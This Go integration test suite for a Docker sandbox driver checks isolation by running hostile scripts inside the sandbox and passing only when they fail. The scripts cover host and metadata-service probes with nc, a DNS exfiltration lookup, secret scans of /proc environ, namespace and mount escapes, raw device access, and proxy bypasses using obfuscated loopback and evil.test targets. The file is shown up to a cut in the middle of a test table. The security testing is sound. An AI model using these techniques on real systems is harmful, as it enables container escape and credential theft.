//go:build integration

package conformance_test

// Hostile commands from inside a docker sandbox. Each case is an attack a
// repository's code or a misled model could try; it passes when the attack
// fails. The driver is development-only and shares the host's kernel, so
// these cases hold it to what it does claim: no way out but kojo-proxy, no
// secret inside, no Docker socket, no namespace or mount games, and limits
// that stop a sandbox from taking the machine down.

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"math/big"
	"net/http"
	"net/http/cgi"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/xavidop/kojo/internal/sandbox"
	"github.com/xavidop/kojo/internal/sandbox/docker"
	"github.com/xavidop/kojo/test/conformance"
)

// forgeCred is a read-only credential on the allowed host, as every forge's
// clone credential is.
const forgeCred = "forge"

// gitImage has git, for the clone through the proxy. It is the image the
// eval stack runs (evals/kojo.eval.yaml).
const gitImage = "alpine/git:v2.54.1@sha256:27279f417b0d0f6267fe22468fb12ecc2dd84783e6b44a6642d1c31f61e174b7"

// attackEnv is one driver on one network, wired to an in-process proxy.
type attackEnv struct {
	bin     string
	network string
	le      *conformance.LocalEgress
	d       *docker.Driver
	// repo is the bare repository the upstream serves at /git/repo.git.
	repo string
}

// newAttackEnv builds a driver on network. Its credential source knows the
// suite's credential and forgeCred, read-only, on the allowed host. The
// upstream also serves a git repository at /git/repo.git, as a forge serves
// a private one: only to requests that carry the credential.
func newAttackEnv(t *testing.T, bin, network string) *attackEnv {
	t.Helper()
	repos := t.TempDir()
	repo := bareRepo(t, repos)
	var secret atomic.Value
	le := conformance.NewLocalEgress(t, conformance.LocalEgressOptions{
		Listen:      conformance.DockerListenHost(),
		DirectHosts: conformance.DockerHostNames(t, bin),
		Upstream:    gitUpstream(t, repos, &secret),
	})
	secret.Store(le.Egress.Secret)
	creds := sandbox.CredentialSourceFunc(func(ctx context.Context, session string, ref sandbox.CredentialRef) ([]sandbox.HostCredential, error) {
		if ref.Name == forgeCred {
			return []sandbox.HostCredential{{
				Name: forgeCred, Host: le.Egress.AllowedEntry(), Header: "Authorization",
				Value: "Bearer " + le.Egress.Secret, Placeholder: sandbox.Placeholder(forgeCred), ReadOnly: true, GitFetch: true,
			}}, nil
		}
		return le.Credentials.Resolve(ctx, session, ref)
	})
	d, err := docker.New(docker.Options{Binary: bin, Network: network, Proxy: le.Proxy, Credentials: creds})
	require.NoError(t, err)
	t.Cleanup(func() {
		ctx, cancel := context.WithTimeout(context.Background(), time.Minute)
		defer cancel()
		if err := d.Teardown(ctx); err != nil {
			t.Errorf("cleanup: %v", err)
		}
	})
	return &attackEnv{bin: bin, network: network, le: le, d: d, repo: repo}
}

// hostGit runs git on the test's machine with no user or system
// configuration, and returns its output.
func hostGit(t *testing.T, home string, args ...string) string {
	t.Helper()
	cmd := exec.Command("git", args...)
	cmd.Env = append(os.Environ(), "HOME="+home, "GIT_CONFIG_NOSYSTEM=1", "GIT_CONFIG_GLOBAL=/dev/null")
	out, err := cmd.CombinedOutput()
	require.NoError(t, err, "git %v: %s", args, out)
	return strings.TrimSpace(string(out))
}

// bareRepo makes repo.git under dir, with one commit on main, accepting
// pushes over HTTP (so only a missing credential can stop one), and
// returns its path.
func bareRepo(t *testing.T, dir string) string {
	t.Helper()
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git is not installed on this machine: the clone through the proxy cannot be served")
	}
	home, work := t.TempDir(), t.TempDir()
	hostGit(t, home, "init", "-q", "-b", "main", work)
	require.NoError(t, os.WriteFile(filepath.Join(work, "README"), []byte("cloned through kojo-proxy\n"), 0o600))
	hostGit(t, home, "-C", work, "add", "README")
	hostGit(t, home, "-C", work, "-c", "user.name=kojo", "-c", "user.email=kojo@example.invalid", "-c", "commit.gpgsign=false", "commit", "-q", "-m", "init")
	repo := filepath.Join(dir, "repo.git")
	hostGit(t, home, "clone", "-q", "--bare", work, repo)
	hostGit(t, home, "-C", repo, "config", "http.receivepack", "true")
	return repo
}

// gitUpstream serves the bare repositories under root over git's smart HTTP
// (git http-backend) at /git/, to requests whose Authorization header holds
// the secret; any other request there gets 401, as a forge answers for a
// private repository. Anything else gets the default answer.
func gitUpstream(t *testing.T, root string, secret *atomic.Value) http.Handler {
	t.Helper()
	bin, err := exec.LookPath("git")
	if err != nil {
		t.Skip("git is not installed on this machine: the clone through the proxy cannot be served")
	}
	backend := &cgi.Handler{
		Path: bin, Root: "/git", Args: []string{"http-backend"},
		Env:        []string{"GIT_PROJECT_ROOT=" + root, "GIT_HTTP_EXPORT_ALL=1", "HOME=" + root, "GIT_CONFIG_NOSYSTEM=1", "GIT_CONFIG_GLOBAL=/dev/null"},
		InheritEnv: []string{"PATH"},
	}
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if !strings.HasPrefix(r.URL.Path, "/git/") {
			_, _ = io.WriteString(w, "conformance upstream\n")
			return
		}
		want, _ := secret.Load().(string)
		if want == "" || !strings.Contains(r.Header.Get("Authorization"), want) {
			w.Header().Set("WWW-Authenticate", `Basic realm="forge"`)
			http.Error(w, "authentication required", http.StatusUnauthorized)
			return
		}
		backend.ServeHTTP(w, r)
	})
}

func (e *attackEnv) create(t *testing.T, tweak func(*sandbox.SandboxSpec)) sandbox.Sandbox {
	t.Helper()
	spec := sandbox.SandboxSpec{
		SessionID: "attack-" + strings.ReplaceAll(t.Name(), "/", "-"),
		Skill:     "attack",
		Image:     conformance.DockerImage(),
		TTL:       time.Hour,
	}
	if tweak != nil {
		tweak(&spec)
	}
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Minute)
	defer cancel()
	sb, err := e.d.Create(ctx, spec)
	require.NoError(t, err)
	t.Cleanup(func() {
		ctx, cancel := context.WithTimeout(context.Background(), time.Minute)
		defer cancel()
		_ = e.d.Destroy(ctx, sb.ID())
	})
	return sb
}

func (e *attackEnv) docker(t *testing.T, args ...string) string {
	t.Helper()
	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Minute)
	defer cancel()
	out, err := exec.CommandContext(ctx, e.bin, args...).CombinedOutput()
	require.NoError(t, err, "docker %v: %s", args, out)
	return strings.TrimSpace(string(out))
}

// hostile runs a script in the sandbox and returns what it printed.
func hostile(t *testing.T, sb sandbox.Sandbox, script string, env map[string]string) sandbox.ExecResult {
	t.Helper()
	ctx, cancel := context.WithTimeout(context.Background(), 4*time.Minute)
	defer cancel()
	res, err := sb.Exec(ctx, sandbox.ExecRequest{Script: script, Env: env, Timeout: 3 * time.Minute, MaxOutput: 1 << 20})
	require.NoError(t, err)
	return res
}

func randomSuffix(t *testing.T) string {
	t.Helper()
	raw := make([]byte, 4)
	_, err := rand.Read(raw)
	require.NoError(t, err)
	return hex.EncodeToString(raw)
}

// hostService starts a TCP service in the Docker host's own network
// namespace (the Linux host, or Docker Desktop's VM), listening on every
// interface, that answers with marker. It stands for whatever a developer's
// machine serves: kōjō's API, Postgres, the proxy's admin port. It returns
// the port.
func hostService(t *testing.T, bin, marker string) string {
	t.Helper()
	name := "kojo-test-hostsvc-" + randomSuffix(t)
	for range 5 {
		n, err := rand.Int(rand.Reader, big.NewInt(20000))
		require.NoError(t, err)
		port := fmt.Sprint(30000 + n.Int64())
		ctx, cancel := context.WithTimeout(context.Background(), 2*time.Minute)
		out, err := exec.CommandContext(ctx, bin, "run", "--detach", "--name", name, "--label", "kojo.test=true",
			"--network", "host", docker.DefaultRelayImage,
			"TCP-LISTEN:"+port+",fork,reuseaddr", "SYSTEM:echo "+marker).CombinedOutput()
		cancel()
		require.NoError(t, err, "start the host service: %s", out)
		t.Cleanup(func() { _ = exec.Command(bin, "rm", "--force", name).Run() })
		time.Sleep(time.Second)
		running, _ := exec.Command(bin, "container", "inspect", "--format", "{{.State.Running}}", name).Output()
		if strings.TrimSpace(string(running)) == "true" {
			return port
		}
		_ = exec.Command(bin, "rm", "--force", name).Run()
	}
	t.Fatal("could not start a service in the Docker host's network namespace")
	return ""
}

// hostAddresses lists the addresses under which a container could reach
// the Docker host: the gateway of every network Docker has (of the sandbox
// network above all), the first address of the sandbox network's subnet,
// and Docker's names for the host.
func hostAddresses(t *testing.T, bin, network string) []string {
	t.Helper()
	seen := map[string]bool{}
	var out []string
	add := func(a string) {
		if a = strings.TrimSpace(a); a != "" && a != "<no value>" && !seen[a] {
			seen[a] = true
			out = append(out, a)
		}
	}
	nets, err := exec.Command(bin, "network", "ls", "--quiet").Output()
	require.NoError(t, err)
	for id := range strings.FieldsSeq(string(nets)) {
		// JSON: the template {{.Gateway}} prints "invalid IP" for none.
		gw, err := exec.Command(bin, "network", "inspect", "--format", "{{json .IPAM.Config}}", id).Output()
		if err == nil {
			var pools []struct{ Gateway string }
			if json.Unmarshal(gw, &pools) == nil {
				for _, p := range pools {
					add(p.Gateway)
				}
			}
		}
	}
	subnet, err := exec.Command(bin, "network", "inspect", "--format", "{{range .IPAM.Config}}{{.Subnet}} {{end}}", network).Output()
	require.NoError(t, err)
	for s := range strings.FieldsSeq(string(subnet)) {
		if base, _, ok := strings.Cut(s, "/"); ok && strings.Count(base, ".") == 3 {
			add(base[:strings.LastIndex(base, ".")] + ".1")
		}
	}
	add("host.docker.internal")
	add("gateway.docker.internal")
	add("192.168.65.254") // Docker Desktop's address of the host
	return out
}

// TestDockerAttackHostIsUnreachable starts a service on the Docker host and
// tries every address of the host from a sandbox. On a network the driver
// reports as enforced, none may answer: a sandbox reaches the proxy and
// nothing else. An internal network whose bridge has an address (plain
// `docker network create --internal`) puts the host on the sandboxes' own
// subnet, so the driver must not call it enforced.
func TestDockerAttackHostIsUnreachable(t *testing.T) {
	bin := conformance.RequireDocker(t)
	marker := "kojo-host-reached-" + randomSuffix(t)
	port := hostService(t, bin, marker)

	probe := func(t *testing.T, network string) (enforced bool, reached []string) {
		t.Helper()
		e := newAttackEnv(t, bin, network)
		h, err := e.d.Health(context.Background())
		require.NoError(t, err)
		sb := e.create(t, nil)
		addrs := hostAddresses(t, bin, network)
		res := hostile(t, sb, `for a in $KOJO_ADDRS; do
  if echo | nc -w 3 "$a" "$KOJO_PORT" 2>/dev/null | grep -q "$KOJO_MARKER"; then echo "reached $a"; fi
done
echo probe-done`, map[string]string{"KOJO_ADDRS": strings.Join(addrs, " "), "KOJO_PORT": port, "KOJO_MARKER": marker})
		require.Contains(t, res.Stdout, "probe-done", res.Stderr)
		for line := range strings.Lines(res.Stdout) {
			if a, ok := strings.CutPrefix(strings.TrimSpace(line), "reached "); ok {
				reached = append(reached, a)
			}
		}
		t.Logf("network %s: enforced=%v (%s); tried %v; reached %v", network, h.EgressEnforced, h.Detail, addrs, reached)
		return h.EgressEnforced, reached
	}

	t.Run("network_the_driver_trusts", func(t *testing.T) {
		network := conformance.NewDockerNetwork(t, bin, true)
		enforced, reached := probe(t, network)
		assert.True(t, enforced, "the test's internal network must be one the driver can enforce egress on")
		assert.Empty(t, reached, "a sandbox reached a service on the Docker host without the proxy")
	})

	t.Run("plain_internal_network", func(t *testing.T) {
		network := "kojo-test-" + randomSuffix(t)
		out, err := exec.Command(bin, "network", "create", "--internal", "--label", "kojo.test=true", network).CombinedOutput()
		require.NoError(t, err, "%s", out)
		t.Cleanup(func() { removeNetwork(t, bin, network) })
		enforced, reached := probe(t, network)
		if len(reached) > 0 {
			assert.False(t, enforced, "the driver reports egress as enforced on a network where a sandbox reaches the host at %v", reached)
		}
	})
}

// removeNetwork removes a network with whatever is still attached to it.
func removeNetwork(t *testing.T, bin, network string) {
	t.Helper()
	ids, _ := exec.Command(bin, "ps", "--all", "--quiet", "--filter", "network="+network).Output()
	for id := range strings.FieldsSeq(string(ids)) {
		name, _ := exec.Command(bin, "inspect", "--format", "{{.Name}}", id).Output()
		_ = exec.Command(bin, "rm", "--force", "--volumes", id).Run()
		if n := strings.TrimPrefix(strings.TrimSpace(string(name)), "/"); n != "" {
			_ = exec.Command(bin, "volume", "rm", "--force", n+"-workspace").Run()
		}
	}
	if out, err := exec.Command(bin, "network", "rm", network).CombinedOutput(); err != nil {
		t.Errorf("cleanup: remove network %s: %v: %s", network, err, out)
	}
}

// TestDockerAttackFromInside runs the attacks that need one sandbox on an
// enforced network: direct routes, DNS, the kernel, secrets, the Docker
// socket, and the proxy's rules.
func TestDockerAttackFromInside(t *testing.T) {
	bin := conformance.RequireDocker(t)
	network := conformance.NewDockerNetwork(t, bin, true)
	e := newAttackEnv(t, bin, network)
	sb := e.create(t, nil)
	allowed := e.le.Egress.AllowedEntry()

	t.Run("no_route_out", func(t *testing.T) {
		// Nothing listens on most of these: what matters is that no
		// connection is made at all. nc prints "open" only on a connection.
		res := hostile(t, sb, `for t in 1.1.1.1:443 8.8.8.8:53 169.254.169.254:80 fd00:ec2::254:80 192.168.65.254:80; do
  a="${t%:*}"; p="${t##*:}"
  if nc -z -w 3 "$a" "$p" 2>/dev/null; then echo "open $t"; fi
done
if ping -c 1 -W 2 1.1.1.1 >/dev/null 2>&1; then echo "open icmp"; fi
ip route
echo done`, nil)
		assert.NotContains(t, res.Stdout, "open ", "a sandbox connected somewhere without the proxy")
		assert.NotContains(t, res.Stdout, "default", "a sandbox has a default route")
	})

	t.Run("no_dns_out", func(t *testing.T) {
		// Docker's resolver answers for the sandbox network's own names. A
		// name on the internet must not resolve: a resolver that forwarded
		// would carry data out in the names asked for.
		res := hostile(t, sb, `for n in example.com one.one.one.one exfil-$(hostname).example.org; do
  if nslookup "$n" 2>/dev/null | sed -n '/^Name:/,$p' | grep -q '^Address'; then echo "resolved $n"; fi
  if getent hosts "$n" >/dev/null 2>&1; then echo "resolved $n"; fi
done
echo done`, nil)
		assert.NotContains(t, res.Stdout, "resolved", "a name on the internet resolved inside the sandbox")
	})

	t.Run("relay_forwards_one_port", func(t *testing.T) {
		res := hostile(t, sb, `proxy="${HTTP_PROXY##*@}"; host="${proxy%:*}"
for p in 22 80 443 2375 3129 5432 8080 9090; do
  if nc -z -w 3 "$host" "$p" 2>/dev/null; then echo "open $p"; fi
done
echo done`, nil)
		assert.NotContains(t, res.Stdout, "open", "the proxy's address in the sandbox serves something besides the proxy port")
	})

	t.Run("no_docker_socket", func(t *testing.T) {
		res := hostile(t, sb, `test -e /var/run/docker.sock && echo "socket /var/run/docker.sock"
test -e /run/docker.sock && echo "socket /run/docker.sock"
find / -xdev -type s 2>/dev/null | sed 's/^/socket /'
grep -E 'docker\.sock|containerd\.sock' /proc/self/mountinfo | sed 's/^/mount /'
env | grep -E '^DOCKER_' | sed 's/^/env /'
echo done`, nil)
		assert.NotContains(t, res.Stdout, "socket", "a sandbox has a socket it could reach the daemon with")
		assert.NotContains(t, res.Stdout, "mount", "a daemon's socket is mounted")
		assert.NotContains(t, res.Stdout, "env DOCKER_", "a sandbox is told where a daemon is")
	})

	t.Run("no_host_processes", func(t *testing.T) {
		res := hostile(t, sb, `for p in /proc/[0-9]*; do tr '\0' ' ' < "$p/cmdline" 2>/dev/null; echo; done`, nil)
		for _, other := range []string{"dockerd", "containerd", "kojo ", "socat", "postgres"} {
			assert.NotContains(t, res.Stdout, other, "a sandbox sees a process outside its container")
		}
	})

	t.Run("privileges", func(t *testing.T) {
		res := hostile(t, sb, `grep -E '^(CapEff|NoNewPrivs|Seccomp):' /proc/self/status`, nil)
		status := map[string]string{}
		for line := range strings.Lines(res.Stdout) {
			k, v, _ := strings.Cut(line, ":")
			status[k] = strings.TrimSpace(v)
		}
		assert.Equal(t, "1", status["NoNewPrivs"], "no_new_privs must be set")
		assert.Equal(t, "2", status["Seccomp"], "a seccomp filter must be applied")
		capEff, ok := new(big.Int).SetString(status["CapEff"], 16)
		require.True(t, ok, "CapEff: %q", status["CapEff"])
		for bit, name := range map[int]string{
			2: "CAP_DAC_READ_SEARCH", 12: "CAP_NET_ADMIN", 13: "CAP_NET_RAW", 16: "CAP_SYS_MODULE", 17: "CAP_SYS_RAWIO",
			19: "CAP_SYS_PTRACE", 21: "CAP_SYS_ADMIN", 22: "CAP_SYS_BOOT", 25: "CAP_SYS_TIME", 33: "CAP_MAC_ADMIN", 38: "CAP_PERFMON", 39: "CAP_BPF",
		} {
			assert.Zero(t, capEff.Bit(bit), "the sandbox has %s", name)
		}
	})

	t.Run("no_namespace_or_mount_games", func(t *testing.T) {
		res := hostile(t, sb, `try() { if "$@" >/dev/null 2>&1; then echo "worked: $*"; fi; }
try mount -t tmpfs none /mnt
try mount -o remount,rw /proc/sys
try unshare -U true
try unshare -m true
try unshare -n true
try unshare -p -f true
try nsenter -t 1 -m -u -n -p true
try arping -c 1 -w 1 -I eth0 127.0.0.1
try sh -c 'echo 1 > /proc/sys/net/ipv4/ip_forward'
try sh -c 'echo 1 > /proc/sysrq-trigger'
try sh -c 'mknod /tmp/kojo-blk b 8 0 && head -c 1 /tmp/kojo-blk'
try sh -c 'mknod /tmp/kojo-mem c 1 1 && head -c 1 /tmp/kojo-mem'
try sh -c 'head -c 1 /dev/kmsg'
echo done`, nil)
		assert.Contains(t, res.Stdout, "done", res.Stderr)
		assert.NotContains(t, res.Stdout, "worked", "a sandbox changed mounts, namespaces, kernel settings or raw devices")
	})

	t.Run("no_secret_in_environment", func(t *testing.T) {
		require.NoError(t, sb.ApplyPolicy(context.Background(), sandbox.Policy{
			EgressAllow: []string{allowed},
			Credentials: []sandbox.CredentialRef{e.le.Egress.Credential, {Name: forgeCred}},
		}))
		secret := e.le.Egress.Secret
		half := len(secret) / 2
		res := hostile(t, sb, `needle="$KOJO_N1$KOJO_N2"; unset KOJO_N1 KOJO_N2
for p in /proc/[0-9]*; do
  if { tr '\0' '\n' < "$p/environ" | grep -qF -- "$needle"; } 2>/dev/null; then echo "found $p"; fi
done
grep -rlF -- "$needle" /etc /tmp /root /run /workspace 2>/dev/null | sed 's/^/found /'
echo done`, map[string]string{"KOJO_N1": secret[:half], "KOJO_N2": secret[half:]})
		assert.Contains(t, res.Stdout, "done")
		assert.NotContains(t, res.Stdout, "found", "the real credential is visible inside the sandbox")
		// The container's own environment (pid 1, and what docker exec
		// starts every process with) does not carry the proxy token either:
		// only each Exec gets it, through the proxy variables.
		res = hostile(t, sb, `tr '\0' '\n' < /proc/1/environ`, nil)
		assert.NotContains(t, res.Stdout, "PROXY", "the container's own environment names the proxy")
	})

	t.Run("proxy", func(t *testing.T) { attackProxy(t, e, sb) })

	t.Run("git_clone_through_the_proxy", func(t *testing.T) {
		// A real git in a sandbox, a real git http-backend upstream that
		// wants the credential, and the proxy between them: the clone
		// works only because the proxy sets the credential on git's fetch,
		// and a push from the clone gets nothing.
		g := e.create(t, func(s *sandbox.SandboxSpec) { s.Image = gitImage })
		repoURL := e.le.Egress.AllowedURL + "/git/repo.git"
		ctx := context.Background()
		gitIn := func(t *testing.T, script string, env map[string]string) sandbox.ExecResult {
			t.Helper()
			full := map[string]string{"URL": repoURL, "GIT_TERMINAL_PROMPT": "0"}
			for k, v := range env {
				full[k] = v
			}
			res := hostile(t, g, script+`; echo "exit=$?"`, full)
			assert.False(t, strings.Contains(res.Stdout+res.Stderr, e.le.Egress.Secret), "the sandbox saw the secret")
			return res
		}

		// Without the credential the upstream refuses. The proxy only
		// tunnels then, so the sandbox sees the upstream's own certificate,
		// which only the proxy trusts: verification is off for this one.
		require.NoError(t, g.ApplyPolicy(ctx, sandbox.Policy{EgressAllow: []string{allowed}}))
		res := gitIn(t, `git clone -q "$URL" without 2>&1`, map[string]string{"GIT_SSL_NO_VERIFY": "1"})
		assert.NotContains(t, res.Stdout, "exit=0", "a clone without the credential worked: %s", res.Stdout)
		value, got := e.le.Received("/git/repo.git/info/refs")
		require.True(t, got, "the clone without the credential reached the upstream: %s", res.Stdout)
		assert.False(t, strings.Contains(value, e.le.Egress.Secret), "the clone without the credential sent it")

		require.NoError(t, g.ApplyPolicy(ctx, sandbox.Policy{
			EgressAllow: []string{allowed},
			Credentials: []sandbox.CredentialRef{{Name: forgeCred}},
		}))
		res = gitIn(t, `git clone -q "$URL" with 2>&1 && cat with/README`, nil)
		require.Contains(t, res.Stdout, "exit=0", "the clone through the proxy failed: %s %s", res.Stdout, res.Stderr)
		assert.Contains(t, res.Stdout, "cloned through kojo-proxy")
		for _, p := range []string{"/git/repo.git/info/refs", "/git/repo.git/git-upload-pack"} {
			value, got := e.le.Received(p)
			require.True(t, got, p)
			assert.True(t, strings.Contains(value, e.le.Egress.Secret), "%s carries the credential", p)
		}

		head := hostGit(t, t.TempDir(), "-C", e.repo, "rev-parse", "main")
		res = gitIn(t, `cd with && echo more >> README && git -c user.name=a -c user.email=a@example.invalid commit -qam change && git push -q origin HEAD:main 2>&1`, nil)
		assert.NotContains(t, res.Stdout, "exit=0", "a push through the proxy worked: %s", res.Stdout)
		value, got = e.le.Received("/git/repo.git/info/refs")
		require.True(t, got)
		assert.False(t, strings.Contains(value, e.le.Egress.Secret), "a push's ref discovery carries no credential")
		_, got = e.le.Received("/git/repo.git/git-receive-pack")
		assert.False(t, got, "the push never got as far as sending its pack")
		assert.Equal(t, head, hostGit(t, t.TempDir(), "-C", e.repo, "rev-parse", "main"), "main did not move")
	})
}

// rawProxy is a script that sends one request, written by the caller as
// printf arguments in $KOJO_REQ with @AUTH@ for the sandbox's proxy
// credentials, to the proxy as the sandbox sees it, and prints the status
// line of the answer.
const rawProxy = `proxy="${HTTP_PROXY#http://}"; auth="${proxy%@*}"; hp="${proxy##*@}"
host="${hp%:*}"; port="${hp##*:}"
b64="$(printf '%s' "${KOJO_AUTH:-$auth}" | base64 | tr -d '\n')"
req="$(printf '%s' "$KOJO_REQ" | sed "s|@AUTH@|$b64|g")"
{ printf "$req"; sleep 3; } | nc -w 5 "$host" "$port" | head -n 1`

// attackProxy tries to get past kojo-proxy's rules from inside a sandbox.
func attackProxy(t *testing.T, e *attackEnv, sb sandbox.Sandbox) {
	allowed := conformance.AllowedHost
	securePort := e.le.Egress.AllowedURL[strings.LastIndex(e.le.Egress.AllowedURL, ":")+1:]
	require.NoError(t, sb.ApplyPolicy(context.Background(), sandbox.Policy{
		EgressAllow: []string{e.le.Egress.AllowedEntry()},
		Credentials: []sandbox.CredentialRef{{Name: forgeCred}},
	}))
	status := func(t *testing.T, req string, env map[string]string) string {
		t.Helper()
		full := map[string]string{"KOJO_REQ": req}
		for k, v := range env {
			full[k] = v
		}
		res := hostile(t, sb, rawProxy, full)
		return strings.TrimSpace(res.Stdout)
	}

	t.Run("connect_targets_off_the_allowlist", func(t *testing.T) {
		// Every way of writing loopback, the metadata service and other
		// names than the allowlisted one. The proxy decides on the CONNECT
		// target, never on a Host header.
		for _, target := range []string{
			"127.0.0.1:" + securePort, "2130706433:" + securePort, "0x7f000001:" + securePort, "017700000001:" + securePort,
			"0177.0.0.1:" + securePort, "127.1:" + securePort, "[::1]:" + securePort, "[::ffff:127.0.0.1]:" + securePort,
			"[::ffff:7f00:1]:" + securePort, "[::127.0.0.1]:" + securePort, "localhost:" + securePort,
			"169.254.169.254:80", "[fd00:ec2::254]:80", "metadata.google.internal:80",
			"sub." + allowed + ":" + securePort, "x" + allowed + ":" + securePort, allowed + ".evil.test:" + securePort,
			allowed + "@evil.test:" + securePort, "evil.test#" + allowed + ":" + securePort,
		} {
			req := "CONNECT " + target + " HTTP/1.1\\r\\nHost: " + allowed + ":" + securePort + "\\r\\nProxy-Authorization: Basic @AUTH@\\r\\n\\r\\n"
			got := status(t, req, nil)
			assert.NotContains(t, got, " 200", "CONNECT %s was let through: %q", target, got)
		}
	})

	t.Run("ports_off_the_allowlist", func(t *testing.T) {
		// The allowlist names the host on its secure port. The same host on
		// the plain port, on 443 or on 22 is refused, by CONNECT and by a
		// plain request, and nothing arrives.
		plainURL := e.le.Egress.DirectURLs[0]
		plainPort := plainURL[strings.LastIndex(plainURL, ":")+1:]
		for _, target := range []string{allowed + ":" + plainPort, allowed + ":443", allowed + ":22"} {
			got := status(t, "CONNECT "+target+" HTTP/1.1\\r\\nHost: "+target+"\\r\\nProxy-Authorization: Basic @AUTH@\\r\\n\\r\\n", nil)
			assert.Contains(t, got, " 403", "CONNECT %s: %q", target, got)
		}
		got := status(t, "GET http://"+allowed+":"+plainPort+"/attack/other-port HTTP/1.1\\r\\nHost: "+allowed+":"+plainPort+"\\r\\nProxy-Authorization: Basic @AUTH@\\r\\nConnection: close\\r\\n\\r\\n", nil)
		assert.Contains(t, got, " 403", "a plain request to the allowed host on another port: %q", got)
		_, ok := e.le.Received("/attack/other-port")
		assert.False(t, ok, "it must not arrive")
	})

	t.Run("absolute_url_decides_not_host_header", func(t *testing.T) {
		plainURL := e.le.Egress.DirectURLs[0]
		plainPort := plainURL[strings.LastIndex(plainURL, ":")+1:]
		got := status(t, "GET http://"+conformance.DeniedHost+":"+plainPort+"/attack/host-header HTTP/1.1\\r\\nHost: "+allowed+"\\r\\nProxy-Authorization: Basic @AUTH@\\r\\nConnection: close\\r\\n\\r\\n", nil)
		assert.Contains(t, got, " 403", "a denied host behind an allowed Host header: %q", got)
		_, ok := e.le.Received("/attack/host-header")
		assert.False(t, ok)
	})

	t.Run("tokens_select_only_their_own_policy", func(t *testing.T) {
		req := "CONNECT " + allowed + ":" + securePort + " HTTP/1.1\\r\\nHost: " + allowed + "\\r\\nProxy-Authorization: Basic @AUTH@\\r\\n\\r\\n"
		require.Contains(t, status(t, req, nil), " 200", "control: the sandbox's own credentials open a tunnel")
		for _, auth := range []string{
			sb.ID() + ":", sb.ID() + ":wrong", sb.ID() + ":kojo-placeholder-" + forgeCred,
			"kojo-0000000000000000:x", ":", sb.ID(),
		} {
			got := status(t, req, map[string]string{"KOJO_AUTH": auth})
			assert.Contains(t, got, " 407", "proxy credentials %q were accepted: %q", auth, got)
		}
	})

	t.Run("read_only_credential_reaches_git_fetch_only", func(t *testing.T) {
		n := 0
		// send makes one request from the sandbox with the credential's
		// placeholder, the way git and API clients there would, and reports
		// what the upstream received. Each request gets a path of its own
		// (a prefix, so the path still ends as the case wants).
		send := func(t *testing.T, method, path, contentType string, extra ...string) (string, bool) {
			t.Helper()
			n++
			p := fmt.Sprintf("/attack-%d%s", n, path)
			args := []string{"curl", "--silent", "--show-error", "--max-time", "20", "--output", "/dev/null", "--write-out", "%{http_code}",
				"--header", "Authorization: Bearer " + sandbox.Placeholder(forgeCred)}
			if method == "HEAD" {
				args = append(args, "--head")
			} else {
				args = append(args, "--request", method)
			}
			if contentType != "" {
				args = append(args, "--header", "Content-Type: "+contentType, "--data-binary", `{"content":"aGk=","message":"m","branch":"main"}`)
			}
			args = append(args, extra...)
			ctx, cancel := context.WithTimeout(context.Background(), time.Minute)
			defer cancel()
			res, err := sb.Exec(ctx, sandbox.ExecRequest{Command: append(args, e.le.Egress.AllowedURL+p)})
			require.NoError(t, err)
			require.Equal(t, "200", strings.TrimSpace(res.Stdout), "%s %s: %s", method, p, res.Stderr)
			u, err := url.Parse(p)
			require.NoError(t, err)
			got, ok := e.le.Received(u.Path)
			require.True(t, ok, "%s %s did not arrive", method, p)
			return got, strings.Contains(got, e.le.Egress.Secret)
		}
		const git = "application/x-git-upload-pack-request"

		// Control: git's ref discovery and fetch carry the credential.
		_, injected := send(t, "GET", "/acme/api.git/info/refs?service=git-upload-pack", "")
		assert.True(t, injected, "git's ref discovery carries the read-only credential")
		_, injected = send(t, "POST", "/acme/api.git/git-upload-pack", git)
		assert.True(t, injected, "git's fetch carries the read-only credential")

		for _, c := range []struct {
			name, method, path, contentType string
			extra                           []string
		}{
			{"push", "POST", "/acme/api.git/git-receive-pack", "application/x-git-receive-pack-request", nil},
			{"api write", "PUT", "/api/v1/repos/acme/api/contents/x", "application/json", nil},
			{"api delete", "DELETE", "/api/v1/repos/acme/api", "", nil},
			{"api patch", "PATCH", "/api/v1/repos/acme/api", "application/json", nil},
			// Forgejo and Gitea create a file with a POST to
			// /contents/{path}, GitLab with a POST to /files/{path}: a file
			// named git-upload-pack makes the path end like git's fetch.
			{"forgejo file create", "POST", "/api/v1/repos/acme/api/contents/git-upload-pack", "application/json", nil},
			{"forgejo nested file create", "POST", "/api/v1/repos/acme/api/contents/docs%2Fgit-upload-pack", "application/json", nil},
			{"gitlab file create", "POST", "/api/v4/projects/1/repository/files/git-upload-pack", "application/json", nil},
			{"gitlab file create, git's content type, query parameters", "POST",
				"/api/v4/projects/1/repository/files/git-upload-pack?branch=x&content=y&commit_message=z", git, nil},
			{"api route spelled in capitals", "POST", "/API/V1/repos/acme/api/contents/git-upload-pack", "application/json", nil},
			{"api route behind a dot segment", "POST", "/x/../api/v1/repos/acme/api/contents/git-upload-pack", "application/json", []string{"--path-as-is"}},
			{"api route behind a double slash", "POST", "//api/v1/repos/acme/api/contents/git-upload-pack", "application/json", []string{"--path-as-is"}},
			{"escaped api route", "POST", "/%61pi/v1/repos/acme/api/contents/git-upload-pack", "application/json", nil},
			{"lower-case method", "post", "/acme/api.git/git-upload-pack", git, nil},
			// GETs that hand out a token which can write: a container
			// registry's, a Conan registry's, and an Actions runner
			// registration token (a runner gets each job's token, which can
			// push). Forgejo creates the registration token if there is
			// none, and its bot is an admin of every enabled repository.
			{"gitlab registry token", "GET", "/jwt/auth", "", nil},
			{"forgejo registry token", "GET", "/v2/token", "", nil},
			{"gitlab conan token", "GET", "/api/v4/packages/conan/v1/users/authenticate", "", nil},
			{"gitlab project conan token", "GET", "/api/v4/projects/1/packages/conan/v2/users/authenticate", "", nil},
			{"forgejo conan token", "GET", "/api/packages/acme/conan/v1/users/authenticate", "", nil},
			{"forgejo runner registration token", "GET", "/api/v1/repos/acme/api/actions/runners/registration-token", "", nil},
			{"forgejo user runner registration token", "GET", "/api/v1/user/actions/runners/registration-token", "", nil},
			{"forgejo org runner registration token", "HEAD", "/api/v1/orgs/acme/actions/runners/registration-token", "", nil},
